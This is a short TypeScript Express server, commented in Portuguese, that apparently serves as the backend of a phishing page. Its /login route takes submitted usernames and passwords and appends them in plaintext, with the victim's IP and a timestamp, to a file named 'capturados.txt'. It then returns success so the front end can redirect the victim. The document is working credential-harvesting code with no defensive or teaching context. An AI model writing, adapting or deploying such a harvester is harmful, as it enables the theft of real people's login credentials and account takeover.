import express, { Request, Response } from "express";
import bodyParser from "body-parser";
import fs from "fs";
import path from "path";

const app = express();
const PORT = process.env.PORT || 3000;

// Middleware para ler dados de formulário
app.use(bodyParser.urlencoded({ extended: true }));

// Servir arquivos estáticos (HTML/CSS/JS)
app.use(express.static(path.join(__dirname, "../public")));

// Capturar dados enviados pelo formulário
app.post("/login", (req: Request, res: Response) => {
  const { usuario, senha } = req.body;
  const ip = req.ip;
  const dataHora = new Date().toLocaleString("pt-BR");

  const log = `Usuário: ${usuario}, Senha: ${senha}, IP: ${ip}, Data: ${dataHora}\n`;
  fs.appendFileSync("capturados.txt", log);
  console.log("Dados capturados:", log.trim());

  // Responde 200 OK, o frontend faz o redirecionamento
  res.sendStatus(200);
});

// Inicia o servidor
app.listen(PORT, () => {
  console.log(`Servidor rodando em http://localhost:${PORT}`);
});